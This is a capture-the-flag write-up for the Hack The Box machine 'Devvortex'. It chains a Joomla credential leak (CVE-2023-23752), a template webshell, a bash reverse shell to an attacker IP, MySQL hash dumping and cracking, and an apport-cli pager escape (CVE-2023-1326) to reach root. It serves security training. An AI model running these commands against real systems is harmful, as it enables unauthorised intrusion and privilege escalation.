# Devvortex

![Devvortex](images/machine.jpg)

## Summary

| | |
|---|---|
| **OS** | Linux (Ubuntu) |
| **Difficulty** | Easy |
| **IP** | 10.129.229.146 |
| **Date** | 2026-12-04 |

A hidden virtual host `dev.devvortex.htb` runs **Joomla 4.2.6**, which is affected by **CVE-2023-23752**, an unauthenticated information-disclosure flaw that leaks the database credentials through the REST API. Those credentials unlock the Joomla administrator panel, where a writable template (`error.php`) is turned into a PHP webshell for a reverse shell as `www-data`. Reusing the leaked MySQL login dumps the `users` table; cracking the `logan` bcrypt hash gives SSH access and the user flag. For root, `logan` may run `apport-cli` as root, and its pager (**CVE-2023-1326**) is escaped to spawn a root shell.

> **Attack path:** Vhost fuzzing → Joomla CVE-2023-23752 creds leak → template webshell → MySQL dump + bcrypt crack → SSH as `logan` → `sudo apport-cli` pager escape (CVE-2023-1326) → root

## Enumeration

```bash
nmap -sS --open -Pn -p- -T5 10.129.229.146
nmap -sVC --open -Pn -p 22,80 -T5 10.129.229.146
```

![nmap scan](images/nmap.jpg)

| Port | Service | Version |
|------|---------|---------|
| 22 | SSH | OpenSSH |
| 80 | HTTP | nginx (redirects to `devvortex.htb`) |

Port `80` redirects to the domain `devvortex.htb`, so it is added to `/etc/hosts`:

```
10.129.229.146  devvortex.htb
```

Directory brute forcing the main site returns only `403` responses, so attention shifts to virtual hosts. Fuzzing the `Host` header reveals a subdomain:

```bash
ffuf -u http://devvortex.htb -H "Host: FUZZ.devvortex.htb" \
  -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-20000.txt -fc 302
```

![ffuf subdomain discovery](images/ffuf-subdomain.jpg)

`dev.devvortex.htb` is found and added to `/etc/hosts`. Browsing it reveals a Joomla site. The version is confirmed by reading the public manifest:

```
http://dev.devvortex.htb/administrator/manifests/files/joomla.xml
```

![Joomla 4.2.6 manifest](images/joomla-version.jpg)

The manifest discloses **Joomla 4.2.6**, which `searchsploit joomla 4.2` flags as vulnerable to **CVE-2023-23752** (information disclosure, Joomla ≤ 4.2.8).

## Exploitation / Foothold

### CVE-2023-23752 — credential disclosure

Joomla ≤ 4.2.8 exposes configuration data through the REST API without authentication (`/api/index.php/v1/config/application?public=true`). A [public PoC](https://github.com/0x0jr/HTB-Devvortex-CVE-2023-2375-PoC) reads the database credentials straight from the response:

```bash
python3 exploit.py http://dev.devvortex.htb/
```

![CVE-2023-23752 credential leak](images/cve-2023-23752.jpg)

```
lewis:P4ntherg0t1n5r3c0n##
```

### Admin panel → PHP webshell

These credentials log into the Joomla administrator panel at `/administrator`. With admin access, the active template `cassiopeia` can be edited, so `error.php` is overwritten with a small command-execution stub:

![Editing error.php](images/template-edit.jpg)

Passing a command through the injected parameter confirms RCE:

![RCE via template](images/rce.jpg)

A reverse shell is triggered through the same parameter:

```
http://dev.devvortex.htb/templates/cassiopeia/error.php?z0ra=bash -c 'bash -i >& /dev/tcp/10.10.15.251/9999 0>&1'
```

```bash
nc -lvp 9999
```

![Reverse shell as www-data](images/reverse-shell.jpg)

### MySQL dump and hash cracking

Internal services are visible with `netstat -ntlp`. Logging into MySQL with the leaked `lewis` credentials and dumping the Joomla users table yields two bcrypt hashes:

```sql
use joomla;
select id,name,username,password from sd4fg_users;
```

![MySQL users dump](images/mysql-dump.jpg)

Cracking the hashes with John and `rockyou.txt`:

```bash
john --format=bcrypt hashes.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

![Cracking logan's hash](images/john-crack.jpg)

```
logan:tequieromucho
```

### SSH as logan

The recovered password works over SSH, giving a stable shell and the user flag:

```bash
ssh logan@10.129.229.146
cat ~/user.txt
```

![SSH access and user flag](images/user-flag.jpg)

## Privilege Escalation

Checking identity and sudo rights:

```bash
id ; sudo -l ; uname -a
/usr/bin/apport-cli --version
```

![sudo rights and apport-cli version](images/apport-cli.jpg)

`logan` may run `apport-cli` as root without restriction:

```
(ALL : ALL) /usr/bin/apport-cli
```

The installed version is `2.20.11`, vulnerable to **CVE-2023-1326**.

### CVE-2023-1326 — pager escape in apport-cli

`apport-cli` displays report contents through a pager (`less`). When launched via `sudo`, the pager runs as **root** without dropping privileges, so escaping it spawns a root shell. Following the [public PoC](https://0xd1eg0.medium.com/cve-2023-1326-poc-c8f2a59d0e00): run the tool to file a bug, choose an option that produces a report, view it so the pager opens, then break out.

```bash
sudo /usr/bin/apport-cli --file-bug
# select a report, then "V" to view; inside the pager:
!/bin/bash
```

![apport-cli pager](images/privesc-root.jpg)

The spawned shell is `root`:

```bash
cat /root/root.txt
```

![Root flag](images/root-flag.jpg)

## Flags

| Flag | Location |
|------|----------|
| User | `/home/logan/user.txt` |
| Root | `/root/root.txt` |

> Flag values are not published.

## Conclusion & Lessons Learned

- **Enumerate virtual hosts, not just directories:** the main site returned only `403`s; the whole attack path lived behind the `dev.` subdomain found by fuzzing the `Host` header.
- **Version banners are free reconnaissance:** the Joomla version was read from a public manifest and mapped directly to CVE-2023-23752.
- **Credential reuse widens the blast radius:** the leaked database password unlocked the admin panel, and the cracked user password was reused for SSH — the same secret kept paying off.
- **Restrict sudo to non-interactive commands:** `apport-cli` is an interactive tool with a pager, and CVE-2023-1326 turned that `NOPASSWD` sudo entry into a straight path to root. Programs that spawn editors or pagers should never be granted via sudo.
